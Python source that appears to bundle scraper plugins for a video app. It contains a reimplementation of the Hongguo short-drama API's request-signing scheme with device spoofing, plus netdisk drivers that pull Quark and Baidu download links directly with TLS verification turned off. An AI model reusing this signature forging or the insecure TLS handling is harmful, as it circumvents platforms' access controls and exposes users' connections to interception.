    CON2 = [[2, 0, 3, 1], [1, 3, 2, 0], [3, 2, 1, 0], [2, 3, 1, 0]]
    ORDER = [[0, 9, 14, 15, 4, 13, 2, 7, 8, 1, 6, 3, 12, 5, 10, 11],
             [0, 9, 14, 11, 4, 13, 2, 3, 8, 1, 6, 15, 12, 5, 10, 7],
             [0, 9, 14, 3, 4, 13, 2, 15, 8, 1, 6, 11, 12, 5, 10, 7],
             [0, 9, 14, 15, 4, 13, 2, 3, 8, 1, 6, 11, 12, 5, 10, 7]]
    WIRE = [6, 5, 3, 4, 2, 7, 1, 0]
    COMPACT = [1, 7, 3, 6, 2, 0, 4, 5]
    INIT = [0xbbb5de72, 0xd4638d5b, 0x92a5f73b, 0x89f8a1c9]

    def __init__(self, key: bytes, khronos: int):
        self.word_size = khronos & 3
        self.box = V5_SBOX[self.word_size * 256:(self.word_size + 1) * 256]
        self.con2 = self.CON2[self.word_size]
        self.order = self.ORDER[self.word_size]
        init = self.INIT[self.word_size]
        initial = b"".join(_le32(init) for _ in range(4))
        mk = bytes(a ^ b for a, b in zip(initial, key))
        expanded = bytearray(mk + bytes(32))
        rounds = 8
        for i in range(4, 12):
            at = 4 * (i - 1)
            a, b, c, d = expanded[at], expanded[at + 1], expanded[at + 2], expanded[at + 3]
            if i & 3 == 0:
                t = ((init >> (rounds & 24)) ^ self.box[b]) & 255
                b = self.box[c]
                c = self.box[d]
                d = self.box[a]
                a = t
            rounds += 2
            expanded[at + 4] = (a ^ expanded[at - 12]) & 255
            expanded[at + 5] = (b ^ expanded[at - 11]) & 255
            expanded[at + 6] = (c ^ expanded[at - 10]) & 255
            expanded[at + 7] = (d ^ expanded[at - 9]) & 255
        self.keys = [[expanded[i * 4 + j] & 255 for j in range(4)] for i in range(12)]

    @staticmethod
    def _matrix(value):
        return [[value[i * 4 + j] & 255 for j in range(4)] for i in range(4)]

    @staticmethod
    def _flat(rows):
        return bytes(rows[i][j] & 255 for i in range(4) for j in range(4))

    def _add(self, rows, key):
        for i in range(4):
            for j in range(4):
                rows[i][j] ^= key[i][j]

    def _add_con(self, rows, ks):
        for i in range(4):
            for j in range(4):
                rows[i][j] ^= ks[i][self.con2[j]]

    def _sub(self, rows):
        for i in range(4):
            for j in range(4):
                rows[i][j] = self.box[rows[i][j]]
        old = [list(r) for r in rows]
        for i in range(4):
            rows[i] = old[self.con2[i]]

    def _shift(self, rows):
        b = self._flat(rows)
        for i in range(16):
            rows[i // 4][i % 4] = b[self.order[i]]

    def _shift_con(self, rows):
        old = [list(r) for r in rows]
        for i in range(4):
            for j in range(4):
                rows[i][j] = old[i][self.con2[j]]

    def _sub_keys(self, start):
        return [list(self.keys[start + i]) for i in range(4)]

    def _block(self, value: bytes) -> bytes:
        rows = self._matrix(value)
        self._add_con(rows, self._sub_keys(0))
        for i in range(1, 3):
            self._sub(rows)
            self._shift(rows)
            if i == 1:
                self._shift_con(rows)
                _aes_mix(rows)
            self._add_con(rows, self._sub_keys(i * 4))
        self._add(rows, self._sub_keys(4))
        return self._flat(rows)

    def encrypt(self, data: bytes, iv: bytes) -> bytes:
        plaintext = bytearray(32)
        for i in range(31):
            at = i * 8
            acc = 0
            for j in range(8):
                byte = data[at + j] if at + j < len(data) else 0
                acc |= (((byte >> self.WIRE[j]) & 1) << self.COMPACT[j])
            plaintext[i] = acc & 255
        plaintext[31] = 1
        blocks = []
        previous = bytes(iv)
        for i in range(0, 32, 16):
            chunk = bytes(x ^ y for x, y in zip(plaintext[i:i + 16], previous))
            previous = self._block(chunk)
            blocks.append(previous)
        key = b"".join(blocks)
        out = bytearray(data)
        for i in range(31):
            at = i * 8
            k = key[i]
            for j in range(8):
                bit = self.WIRE[j]
                mask = (1 << bit) & 255
                if at + j < len(out):
                    out[at + j] = (out[at + j] & (~mask & 255)) | (((k >> self.COMPACT[j]) & 1) << bit)
        return key[-1:] + bytes(out)

def _aes_xt(x):
    return ((x << 1) ^ (0x1b if x & 128 else 0)) & 255

def _aes_mix(rows):
    for i in range(4):
        t = rows[0][i] ^ rows[1][i] ^ rows[2][i] ^ rows[3][i]
        u = rows[0][i]
        rows[0][i] ^= t ^ _aes_xt(rows[0][i] ^ rows[1][i])
        rows[1][i] ^= t ^ _aes_xt(rows[1][i] ^ rows[2][i])
        rows[2][i] ^= t ^ _aes_xt(rows[2][i] ^ rows[3][i])
        rows[3][i] ^= t ^ _aes_xt(rows[3][i] ^ u)

def _query_of(url: str) -> str:
    return url.split("?", 1)[1] if "?" in url else ""

def medusa_v5(url: str, body: bytes | None, khronos: int, who) -> str:
    body_md5 = hashlib.md5(body).digest() if body else bytes(16)
    query = _query_of(url)
    query_sm3 = _sm3(query.encode())
    f13 = hash_f13_v5(query_sm3, body_md5, _le32(khronos), khronos)
    version = who.get("version_name", "7.4.3.32")
    nonce = base64.urlsafe_b64encode(bytes(random.getrandbits(8) for _ in range(18))).decode().rstrip("=")
    started = int(time.time() * 1000)
    device_info = _proto([
        (1, 1, "sint32"), (2, 2, "sint32"), (3, "8662", "string"),
        (4, who.get("device_id", ""), "string"), (5, nonce, "string"), (6, "!noperm!", "string"),
        (12, "Asia/Shanghai,8", "string"), (13, "zh_CN", "string"),
        (22, who.get("os_version", "12"), "string"), (25, started, "sint64"),
        (30, who.get("device_type", "PGT-AN10"), "string"), (31, "HONOR", "string"),
        (32, who.get("device_type", "PGT-AN10"), "string"), (34, "HONOR", "string")])
    env = _proto([
        (6, "v04.10.03.04-bugfix", "string"), (8, who.get("channel", "vivo_8662_64"), "string"),
        (12, device_info, "message"), (14, version, "string")])
    message = _proto([
        (1, V5_MAGIC, "bytes"), (2, 5, "sint32"), (3, _rnd_int32(), "sint32"),
        (4, "8662", "string"), (5, who.get("device_id", ""), "string"), (6, V5_LICENSE, "string"),
        (7, version, "string"), (8, "v04.10.03-ml-android", "string"),
        (9, 0x040A0300, "sint32"), (10, bytes(8), "bytes"),
        (12, khronos, "sint64"), (13, f13, "bytes"), (14, query_sm3[:6], "bytes"),
        (15, _proto([(1, 1, "sint32"), (2, 1, "sint32"), (3, 1, "sint32"), (5, 1, "sint32")]), "message"),
        (17, khronos, "sint64"), (20, "none", "string"), (21, V5_FIELD21, "sint32"),
        (23, env, "message"),
        (24, '{"cmr":16777216,"cmr2":16777216,"un_h":11,"vpn":0,"kd":0,"dyn":"","do":1,"tk":true}', "string")])
    sign_nonce = _rnd_int32() & U32
    hash_bytes, seed = get_key_hash(V5_SIGN_KEY, sign_nonce)
    transformed = bytearray(_xmxor(message, hash_bytes))
    transformed = bytearray(bytes(8) + bytes(transformed))
    transformed.reverse()
    for i in range(len(transformed)):
        transformed[i] = (transformed[i] ^ seed[(~i) & 3]) & 255
    check = (((query_sm3[0] & 63) << 14) | 0x18000001 | ((f13[0] & 63) << 8)) & U32
    packed = (bytes([0xca]) + _le32(_rnd_int32() & U32) + _le32(check) + bytes(transformed)
              + bytes([(sign_nonce >> 16) & 255, (sign_nonce >> 24) & 255]))
    encrypted = AesV5(hashlib.md5(V5_SIGN_KEY[:16]).digest(), khronos).encrypt(
        packed, hashlib.md5(V5_SIGN_KEY[16:32]).digest())
    prefix = bytearray(_le32(5) + V5_MAGIC)
    ts_le = _le32(khronos)
    for i in range(len(prefix)):
        prefix[i] ^= ts_le[i & 3]
    return base64.b64encode(bytes(prefix)
                           + bytes([sign_nonce & 255, (sign_nonce >> 8) & 255, 0, 1])
                           + encrypted).decode()

def encode_v5_query(values) -> str:
    def enc(v):
        out = quote(str(v), safe="-_.!~*'()")
        for ch, rep in (("!", "%21"), ("'", "%27"), ("(", "%28"), (")", "%29")):
            out = out.replace(ch, rep)
        return out
    return "&".join(enc(k) + "=" + enc(v) for k, v in values.items())

def branch_v5(query: str, body: bytes | None, khronos: int) -> int:
    body_md5 = hashlib.md5(body).digest() if body else bytes(16)
    q = _sm3(query.encode())
    iv = get_iv(0x20230928, q)
    iv = get_iv(iv, body_md5)
    iv = get_iv(iv, _le32(khronos))
    return 0 if (iv & 15) == 12 else 1

def sign_playback_v5(base: str, values, body: bytes | None, now_ms: int):
    ts = now_ms // 1000
    for offset in range(1024):
        ticket = now_ms + offset
        merged = dict(values)
        merged["_rticket"] = str(ticket)
        query = encode_v5_query(merged)
        if branch_v5(query, body, ts) != 0:
            continue
        url = base + "?" + query
        headers = {"x-khronos": str(ts), "x-helios": helios_v5(ts), "x-medusa": medusa_v5(url, body, ts, values)}
        if body:
            headers["Content-Type"] = "application/json; charset=utf-8"
            headers["x-ss-stub"] = hashlib.md5(body).hexdigest().upper()
        return url, headers
    raise RuntimeError("无法生成播放签名")




# ---- v5 兜底挂载：主链路抛错时最后试一次 v5，仍失败则抛原错误 ----
_p114_video_model_orig = _video_model


def _video_model(video_id: str, config=None, deadline=None):
    try:
        return _p114_video_model_orig(video_id, config, deadline)
    except Exception:
        try:
            model = _video_model_v5(video_id, config or {})
        except Exception:
            model = None
        if model:
            return model
        raise


# ---- 设备键兼容：_Mx2Mixin/_MergeMixin 读 self.device_id，基座内部用 self.devid ----
if not hasattr(Spider, "device_id"):
    Spider.device_id = property(lambda self: str(getattr(self, "devid", "") or ""))

# ===== 红果显季-修复版(1)：video_model/v1 新形态（并列实现，排在 _p114__v5_vm_model 之后）=====
# 与 _p114__v5_vm_model 同端点、不同参数集与解析层级：参数集 7.4.5.32、payload 顶层带 video_id、
# gzip(mtime=0)、allow_redirects=False、响应三级兜底。两者互为兜底，任一成功即返回。

_XS_FIX_VM_API = "https://api5-normal-sinfonlinea.fqnovel.com/novel/player/video_model/v1/"

def _xs_fix_video_model_v1(video_id: str, config) -> dict:
    import gzip as _gz
    vid = _text(video_id)
    if not vid.isdigit():
        raise HongguoPluginError("分集编号无效")
    devices = _device_config(config)
    values = {
        "aid": "8662", "app_name": "novelread",
        "version_code": "74532", "version_name": "7.4.5.32",
        "update_version_code": "74532", "manifest_version_code": "74532",
        "os": "android", "ssmix": "a", "channel": "update_64",
        "device_platform": "android", "device_type": "25053RT47C",
        "device_brand": "Redmi", "os_version": "16", "os_api": "36",
        "ac": "wifi", "language": "zh", "host_abi": "arm64-v8a",
        "iid": devices["iid"], "device_id": devices["device_id"],
    }
    bp = {
        "detail_page_version": 0, "device_level": 1,
        "disable_digg_stat": False, "disable_video_relate_book": True,
        "dr_scene": "player", "need_all_video_definition": True,
        "need_mp4_align": False, "use_os_player": False,
        "use_server_dns": False, "video_platform": 1024,
    }
    payload = {"biz_param": bp, "mixed_video_id_map": {"1004": [vid]}, "video_id": vid}
    body = _gz.compress(json.dumps(payload, ensure_ascii=False, separators=(",", ":")).encode("utf-8"), mtime=0)
    url, sig_headers = sign_playback_v5(_XS_FIX_VM_API, values, body, int(time.time() * 1000))
    headers = {"User-Agent": _XS_FIX_VM_UA, "Content-Encoding": "gzip", "Accept": "application/json"}
    headers.update(sig_headers)
    _diag("v5 vm 取流请求 vid=%s iid=%s device_id=%s" % (vid, devices["iid"], devices["device_id"]))
    resp = requests.post(url, data=body, headers=headers, timeout=20, allow_redirects=False)
    raw = resp.content or b""
    _diag("v5 vm 取流响应 HTTP %s len=%d" % (resp.status_code, len(raw)))
    if resp.status_code != 200:
        raise HongguoPluginError("video_model 接口 HTTP %d" % resp.status_code)
    root = _json_response(resp)
    if not isinstance(root, Mapping):
        raise HongguoPluginError("video_model 响应不是 JSON")
    code = int(root.get("Code", root.get("code", 0)) or 0)
    if code != 0:
        raise HongguoPluginError("video_model 接口错误码 %s" % code)
    data = root.get("data")
    if not isinstance(data, Mapping) or not data:
        raise HongguoPluginError("video_model 接口未返回 data")
    raw_model = data.get("video_model")
    if raw_model is None:
        entry = data.get(vid)
        if entry is None:
            bucket = data.get("1004")
            if isinstance(bucket, Mapping):
                entry = bucket.get(vid) or next((v for v in bucket.values() if isinstance(v, Mapping)), None)
        if isinstance(entry, Mapping):
            raw_model = entry.get("video_model")
    if isinstance(raw_model, str):
        raw_model = json.loads(raw_model)
    if not isinstance(raw_model, Mapping) or not raw_model:
        raise HongguoPluginError("video_model 为空")
    return dict(raw_model)


def _xs_fix_vm_entry(video_id: str) -> dict:
    """适配 p114 的 fetch 约定：返回 {'video_model': model}。"""
    return {"video_model": _xs_fix_video_model_v1(video_id, {})}



# ==================== 内嵌: 久久短剧 ====================# -*- coding: utf-8 -*-
# OK影视专用爬虫插件 | 基于 base.spider | 久久看剧 20.90kan.cc
# 网盘驱动（夸克全套 + 百度全套）原样提取自「木偶4k」，已剔除 UC。
# 站点层解析 Z-Blog 页面：分类列表/详情页/搜索页，网盘链接交给木偶驱动解析。
# 百度 dlink 走「无限」签名直取 + 本地多线程分片代理；夸克优先免登录游客直链。
# -*- coding: utf-8 -*-
# OK影视专用爬虫插件 | 基于 base.spider | 木偶4k 网盘采集源
# 扁平化单文件版：夸克/UC/百度 三个网盘驱动 + 多线程分片代理 + CK 相对路径读取。
# 全部为真实静态代码（无 exec / 无内联字符串模块），功能与原「木偶4k_多线程版.py」完全一致。
# 百度链路对齐 CWP jar「无限」模式：share/list 签名直取 dlink（不转存、不删副本），
#       配合本地 multithreading 分片代理（chunk=512 / thread=16，type=2 语义）。

import os
import re
import sys
import json
import time
import threading
import gzip
import zlib
import ssl
import hashlib
import random
import urllib.error
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor

# OK影视内置 requests；缺失时公共底座自动降级 urllib
try:
    import requests as _requests
    try:
        _requests.packages.urllib3.disable_warnings()
    except Exception:
        pass
except Exception:
    _requests = None

# OK影视要求 class Spider(BaseSpider)；独立测试环境无该模块时给一个空基类
try:
    sys.path.append('..')
    from base.spider import Spider as _BaseSpider
except Exception:
    class _BaseSpider(object):
        def init(self, extend=""):
            pass


# =====================================================================
# 公共底座（对应原 pan_base 内联模块）
# =====================================================================
UA_PC = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
         "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")

_CTX = ssl.create_default_context()
_CTX.check_hostname = False
_CTX.verify_mode = ssl.CERT_NONE

_DEBUG = True


def log(*a):
    if not _DEBUG:
        return
    _line = "[pan] " + " ".join(str(x)[:400] for x in a)
    try:
        print(_line)
    except Exception:
        pass

try:
    _BASE_DIR = os.path.dirname(os.path.abspath(__file__))
except NameError:
    _BASE_DIR = "."
# 日志不再写本地文件，log() 仅 print 到 logcat。
_LOG_FILE = None

_CACHE_FILE = os.path.join(_BASE_DIR, ".pan_cache.json")
_MEM = None


def _load_cache():
    global _MEM
    if _MEM is None:
        try:
            with open(_CACHE_FILE, encoding="utf-8") as f:
                _MEM = json.load(f)
        except Exception:
            _MEM = {}
    return _MEM


def kv_set(key, val):
    c = _load_cache()
    c[key] = val
    try:
        with open(_CACHE_FILE, "w", encoding="utf-8") as f:
            json.dump(c, f)
    except Exception:
        pass


def kv_get(key, default=""):
    return _load_cache().get(key, default)


def md5_hex(s):
    if isinstance(s, str):
        s = s.encode("utf-8")
    return hashlib.md5(s).hexdigest()


def sha256_hex(s):
    if isinstance(s, str):
        s = s.encode("utf-8")
    return hashlib.sha256(s).hexdigest()


def jloads(s, default=None):
    if isinstance(s, (dict, list)):
        return s
    if not isinstance(s, str):
        return default
    try:
        return json.loads(s)
    except Exception:
        return default


def jdumps(o):
    return json.dumps(o, ensure_ascii=False)


def to_query(obj):
    parts = []
    for k, v in obj.items():
        if v is None:
            continue
        parts.append("%s=%s" % (k, urllib.parse.quote(str(v), safe="")))
    return "&".join(parts)


class Resp(object):
    __slots__ = ("code", "content", "headers", "url")

    def __init__(self, code, content, headers, url=""):
        self.code = code
        self.content = content
        self.headers = headers
        self.url = url

    def json(self, default=None):
        return jloads(self.content, default)

    def __repr__(self):
        return "<Resp %s %s>" % (self.code, (self.content or "")[:80])


# 连接池会话：复用 TCP/TLS 连接，解决播放卡顿（每次请求重新握手很慢）
try:
    _Session = _requests.Session() if _requests is not None else None
    if _Session is not None:
        _Session.verify = False
except Exception:
    _Session = None


try:
    import threading as _threading
    _tls = _threading.local()
    _HAS_REQUESTS = _requests is not None
except Exception:
    _tls = None
    _HAS_REQUESTS = False


def _get_session():
    if not _HAS_REQUESTS or _tls is None:
        return None
    sess = getattr(_tls, "session", None)
    if sess is None:
        try:
            sess = _requests.Session()
            sess.verify = False
        except Exception:
            sess = None
        _tls.session = sess
    return sess

def _get_session():
    if not _HAS_REQUESTS or _tls is None:
        return None
    sess = getattr(_tls, "session", None)
    if sess is None:
        try:
            sess = _requests.Session()
            sess.verify = False
        except Exception:
            sess = None
        _tls.session = sess
    return sess

def http(url, method="GET", headers=None, body=None, data=None,
         timeout=25, retry=1, raw=False, allow_redirects=True):
    """统一请求。data= 等价于原 js 的 data（自动 JSON 序列化）。
    allow_redirects=False 时不跟随 302，用于读取 Location 头（百度 dlink 取直链）。
    优先用 requests.Session（连接复用/更快）；不可用时降级 urllib。"""
    if data is not None and body is None:
        body = data
    h = {}
    if headers:
        for k, v in headers.items():
            if v is not None:
                h[k] = v
    if _Session is not None:
        kw = {}
        if body is not None:
            if isinstance(body, (dict, list)):
                kw["json"] = body
            else:
                if not any(k.lower() == "content-type" for k in h):
                    h["Content-Type"] = "application/json"
                kw["data"] = body
        last = None
        for _ in range(max(1, retry + 1)):
            try:
                r = _Session.request(method.upper(), url, headers=h, timeout=timeout,
                                     allow_redirects=allow_redirects, **kw)
                content = r.content
                hs = {k.lower(): v for k, v in r.headers.items()}
                if raw:
                    return Resp(r.status_code, content, hs, getattr(r, "url", url))
                try:
                    text = content.decode("utf-8")
                except Exception:
                    text = content.decode("utf-8", "ignore")
                return Resp(r.status_code, text, hs, getattr(r, "url", url))
            except Exception as e:
                last = e
        log("http fail(requests)", url[:120], last)
        return Resp(0, "", {}, url)
    # 降级：urllib
    if body is not None:
        if isinstance(body, (dict, list)):
            body = jdumps(body)
            if not any(k.lower() == "content-type" for k in h):
                h["Content-Type"] = "application/json"
        if isinstance(body, str):
            body = body.encode("utf-8")
    req = urllib.request.Request(url, data=body,
                                 headers=dict({"User-Agent": UA_PC, "Accept": "*/*"}, **h),
                                 method=method.upper())
    last = None
    for _ in range(max(1, retry + 1)):
        try:
            if allow_redirects:
                _opener = urllib.request.build_opener()
            else:
                _opener = urllib.request.build_opener(_NoRedirect())
            with _opener.open(req, timeout=timeout, context=_CTX) as r:
                content = r.read()
                enc = (r.headers.get("Content-Encoding") or "").lower()
                if enc == "gzip":
                    try:
                        content = gzip.decompress(content)
                    except Exception:
                        pass
                elif enc == "deflate":
                    try:
                        content = zlib.decompress(content)
                    except Exception:
                        pass
                hs = {k.lower(): v for k, v in r.headers.items()}
                if raw:
                    return Resp(r.status, content, hs, url)
                try:
                    text = content.decode("utf-8")
                except Exception:
                    text = content.decode("utf-8", "ignore")
                return Resp(r.status, text, hs, url)
        except urllib.error.HTTPError as e:
            try:
                txt = e.read()
                enc = (e.headers.get("Content-Encoding") or "").lower()
                if enc == "gzip":
                    txt = gzip.decompress(txt)
                txt = txt.decode("utf-8", "ignore")
            except Exception:
                txt = ""
            hs = {k.lower(): v for k, v in (e.headers or {}).items()}
            return Resp(e.code, txt, hs, url)
        except Exception as e:
            last = e
    log("http fail(urllib)", url[:120], last)
    return Resp(0, "", {}, url)


def http_stream(url, headers=None, max_bytes=0, timeout=30, allow_redirects=True):
    """流式读取，最多读 max_bytes 字节即停止（<=0 不限制）。
    探测/首包专用：即使源站忽略 Range 返回整文件，也绝不把整个文件读进内存，
    从根上杜绝「光跑流量没画面」。返回 Resp(code, bytes, headers, final_url)。"""
    h = {}
    if headers:
        for k, v in headers.items():
            if v is not None:
                h[k] = v
    # 关键修复(卡顿根因)：用线程本地持久 Session 而非模块级 _requests.get()。
    # 模块级 get() 每次调用都新建连接、用完即关 → 每个分片一次全新 TCP+TLS 握手，
    # 一批 32 片就是 32 次握手，每批都付，这是"参数怎么调都卡"的固定开销。
    # _get_session() 是线程本地 Session，配合常驻线程池，worker 线程长期存活，
    # 同一连接可跨分片、跨请求复用，握手次数从"每片一次"降到"每线程一次"。
    _sess = _get_session()
    if _sess is not None:
        try:
            r = _sess.get(url, headers=h, timeout=timeout, stream=True,
                          allow_redirects=allow_redirects)
            hs = {k.lower(): v for k, v in r.headers.items()}
            buf = bytearray()
            try:
                cs = min(65536, max(1, max_bytes)) if max_bytes > 0 else 65536
                for chunk in r.iter_content(cs):
                    if not chunk:
                        continue
                    buf.extend(chunk)
                    if max_bytes > 0 and len(buf) >= max_bytes:
                        break
            finally:
                try:
                    r.close()
                except Exception:
                    pass
            return Resp(r.status_code, bytes(buf), hs, getattr(r, "url", url))
        except Exception as e:
            log("http_stream fail(session)", url[:120], e)
            return Resp(0, b"", {}, url)
    req = urllib.request.Request(url,
                                 headers=dict({"User-Agent": UA_PC, "Accept": "*/*"}, **h),
                                 method="GET")
    try:
        opener = urllib.request.build_opener() if allow_redirects else urllib.request.build_opener(_NoRedirect())
        with opener.open(req, timeout=timeout, context=_CTX) as r:
            hs = {k.lower(): v for k, v in r.headers.items()}
            body = r.read(max_bytes) if max_bytes > 0 else r.read()
            return Resp(r.status, body, hs, getattr(r, "url", url))
    except urllib.error.HTTPError as e:
        hs = {k.lower(): v for k, v in (e.headers or {}).items()}
        body = e.read(max_bytes) if max_bytes > 0 else e.read()
        return Resp(e.code, body, hs, getattr(e, "url", url))
    except Exception as e:
        log("http_stream fail(urllib)", url[:120], e)
        return Resp(0, b"", {}, url)

class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def req(url, **kw):
    return http(url, **kw)


# ------------------------------------------------------------------ 视频判定
VIDEO_EXT = re.compile(r"\.(mp4|mkv|avi|mov|flv|wmv|ts|m2ts|m3u8|rmvb|webm|mpg|mpeg|iso)$", re.I)
MUSIC_EXT = re.compile(r"\.(mp3|flac|wav|aac|m4a|ape|ogg)$", re.I)


def is_video(name):
    return bool(VIDEO_EXT.search(name or ""))


MASK_EXT = re.compile(r"\.(7z|rar|zip|tar|gz|tgz|bz2|xz)$", re.I)
_EP_ANY = re.compile(r"(?:S\d{1,2}E)?\d{1,4}|第\d{1,4}[集话期]", re.I)
_MASK_SIZE_MAX = 8 * 1024 ** 3  # 单集视频上限 8GB；更大的 .zip 多为真合集压缩包


def is_masked_video(name, size=0):
    """判断压缩包后缀文件是否为「防和谐伪装的单集视频」。
    带集数命名(201 4K.7z/第05集.rar)或体积落在单集视频区间(200MB~8GB)即视为视频；
    超大文件(如 12GB 的 001-019.zip)是真正的合集压缩包，排除。"""
    n = name or ""
    if not MASK_EXT.search(n):
        return False
    try:
        sz = int(size or 0)
    except Exception:
        sz = 0
    has_ep = bool(re.search(r"\d{1,4}", n)) and bool(_EP_ANY.search(n))
    if has_ep:
        return not (sz > _MASK_SIZE_MAX)
    return bool(sz and 200 * 1024 ** 2 <= sz <= _MASK_SIZE_MAX)


def is_video_or_music(name, size=0):
    if VIDEO_EXT.search(name or "") or MUSIC_EXT.search(name or ""):
        return True
    return is_masked_video(name, size)


_EP_PAT = re.compile(r"(?:S(\d{1,2}))?[Ee](\d{1,4})|第(\d{1,4})[集话期]|(\d{1,4})\.(?:mp4|mkv|avi|ts|m3u8|mp3|m4a|flac|aac|wav|7z|rar|zip|tar|gz|tgz|bz2|xz)", re.I)


def _ep_key(name):
    m = _EP_PAT.search(name or "")
    if m:
        if m.group(1) or m.group(2):
            return (int(m.group(1) or 0), int(m.group(2)))
        if m.group(3):
            return (0, int(m.group(3)))
        if m.group(4):
            ep = int(m.group(4))
            # 纯数字文件名：1080/720/480/2160 是分辨率不是集数；超过 500 也基本不是集数
            if ep in (480, 720, 1080, 2160) or ep > 500:
                return (0, 0)
            return (0, ep)
    # 防和谐命名「201 4K.7z」「231 4K V2.rar」：集数在开头，与后缀隔着 4K/分辨率/版本
    # 兼容本站常见命名：'10-.高码率.mp4'（集数后跟 - 或 . 再接码率）、
    # '01~.mp4'、'10 高码率' 等：在原"分辨率/版本/分隔符"候选基础上，
    # 扩展支持 - ~ ～ 空格 及中文描述开头。保留分辨率作为整体候选排在前面，
    # 使 '4K.mp4' 不会被拆成集数 4（分辨率必须整段跟在数字后才匹配）。
    lead = re.match(r"^\s*(\d{1,4})(?!\d)\s*(?:4K|1080[Pp]?|720[Pp]?|2160[Pp]?|V\d|[.\-_~～ \u4e00-\u9fa5]|$)",
                    name or "", re.I)
    if lead:
        ep = int(lead.group(1))
        if ep not in (480, 720, 1080, 2160) and ep <= 500:
            return (0, ep)
    return (0, 0)


def sort_video_list(lst, name_key="file_name"):
    """剧集智能排序：
    - 先按「画质版本」分组(普通版 01..09 连续，4K版 01..09 连续)，组内季+集升序；
    - 若某个画质占>=70%(说明只是命名不统一、并非真多版本)，则忽略版本、纯按集数升序；
    - 认不出集数的排最后保持原序。
    """
    if not lst:
        return []
    _vidext = r"\.(mp4|mkv|avi|mov|flv|wmv|ts|m2ts|m3u8|rmvb|webm|mpg|mpeg|iso)$"
    def _sig(n):
        b = re.sub(_vidext, "", n or "", flags=re.I)
        b = re.sub(r"^\s*(?:[Ss]\d{1,2}[Ee])?\s*\d{1,4}\s*[集话期]?[\s._\-~～]*", "", b)
        b = re.sub(r"^第\s*\d{1,4}\s*[集话期][\s._\-~～]*", "", b)
        b = re.sub(r"[\s._\-~～]", "", b).lower()
        # 去掉「临时/tmp」等噪音，只保留画质标识(4k/1080p...)
        b = re.sub(r"临时|tmp|temp|修复版?", "", b)
        return b
    items = []
    for i, v in enumerate(lst):
        n = v.get(name_key) or v.get("file_name") or v.get("name") or ""
        k = _norm_ep_key(n)
        items.append((i, v, k, _sig(n)))
    # 统计有集号文件的画质分布：某画质>=70% 视为命名噪音，退化为纯集数排序
    sigs = [s for _, _, k, s in items if k[1] > 0]
    dominant = False
    if sigs:
        from collections import Counter
        dominant = Counter(sigs).most_common(1)[0][1] / len(sigs) >= 0.7
    out = []
    for i, v, k, sig in items:
        use_sig = "" if dominant else sig
        if not k[1]:
            rank = (1, use_sig, 0, 0, i)
        else:
            rank = (0, use_sig, k[0], k[1], i)
        out.append((rank, v))
    out.sort(key=lambda x: x[0])
    return [x[1] for x in out]


def _norm_ep_key(name):
    """归一化集数 key：保留季号，纯数字占位默认归到第 1 季。
    01.mp4(0,1) 与 S01E01(1,1) 都归到 (1,1) 视为同一集；
    S02E01(2,1) 保留季号，不会被误删。"""
    sea, ep = _ep_key(name)
    if not ep:
        return (0, 0)
    return (sea if sea else 1, ep)


def dedup_videos(lst, name_key="file_name"):
    """同一集去重并按集号升序（修复夸克/百度选集混乱 + 播放转圈）：
    - 只按「季+集号」分组：同集多版本只留一个，优先「可稳定播放」的版本；
    - 版本优先级：普通mp4/mkv > 4K/高码率 > iso / 4K60帧极清（后两者易转圈/0KB/s）；
      同优先级内取体积较大者(画质更高)。
    - 认不出集号的(宣传片/花絮)沉底，按清洗文件名去重；
    - 片头/片尾/op/ed 等按文件名精确过滤，不误伤正片。
    """
    if not lst:
        return []
    # 过滤片头/片尾：这些不是正片，按文件名精确识别，避免误伤正片
    def _is_extra(n):
        b = re.sub(r"\.(mp4|mkv|avi|mov|flv|wmv|ts|m2ts|m3u8|rmvb|webm|mpg|mpeg|iso|mp3|m4a|flac|aac|wav|7z|rar|zip|tar|gz|tgz|bz2|xz)$", "", n or "", flags=re.I)
        b = re.sub(r"[\s._\-()\[\]【】]", "", b).lower()
        return b in ("片头", "片尾", "op", "ed", "preview", "sample", "预告", "花絮")
    lst = [v for v in lst if not _is_extra(v.get(name_key) or v.get("file_name") or v.get("name") or "")]

    def _quality(v):
        n = (v.get(name_key) or v.get("file_name") or v.get("name") or "").lower()
        try:
            sz = int(v.get("size") or 0)
        except Exception:
            sz = 0
        bad_iso = n.endswith(".iso")
        bad_60 = bool(re.search(r"60帧|60fps|极清", n))
        # 优先级：普通(2) > 4K/高码率(1) > iso/60帧极清(0)；同级取体积大者
        tier = 0 if (bad_iso or bad_60) else (1 if re.search(r"4k|高码率|超清|2160", n) else 2)
        return (tier, sz)

    best = {}
    order = []
    for i, v in enumerate(lst):
        n = v.get(name_key) or v.get("file_name") or v.get("name") or ""
        k = _norm_ep_key(n)
        if k and k[1] > 0:
            grp = ("ep", k[0], k[1])   # 季+集号，同集归一
        else:
            grp = ("nm", re.sub(r"[\s._\-]", "", n).lower())  # 认不出集号：按名去重，沉底
        q = _quality(v)
        if grp not in best:
            best[grp] = (q, i, v)
            order.append(grp)
        elif q > best[grp][0]:
            best[grp] = (q, i, v)
    out = [best[g][2] for g in order]
    # 季+集号升序；认不出集号的(grp[0]=="nm")沉底并保持相对原序
    def _rank(v):
        n = v.get(name_key) or v.get("file_name") or v.get("name") or ""
        k = _norm_ep_key(n)
        return (1, 0, 0) if not (k and k[1] > 0) else (0, k[0], k[1])
    out.sort(key=_rank)
    return out


def _clean_ep_label(name):
    """生成干净的选集名：认出集数→「第NN集」；认不出→清洗技术噪音后截短。"""
    raw = name or ""
    # 先修 HTML 实体残留（39;s.Story 实为 &#39;s.Story → 's.Story）
    s = (raw.replace("&#39;", "'").replace("&39;", "'").replace("&apos;", "'")
            .replace("&quot;", '"').replace("&amp;", "&").replace("&nbsp;", " "))
    s = re.sub(r"\b39;(?=[A-Za-z])", "", s)
    s = re.sub(r"\.(mp4|mkv|avi|mov|flv|wmv|ts|m2ts|rmvb|webm|mpg|mpeg|iso|mp3|m4a|flac|aac|wav|7z|rar|zip|tar|gz|tgz|bz2|xz)$", "", s, flags=re.I)

    s = re.sub(r"[\[\]【】]", " ", s)
    # 优先识别集数：先把 x264/x265/H264/H265 等编码替换掉，避免被当成「第264集」
    safe_raw = re.sub(r"(?:[xXhH]\.?26[45]|HEVC|AVC)", " ", raw)
    sea, ep = _ep_key(safe_raw)
    if ep:
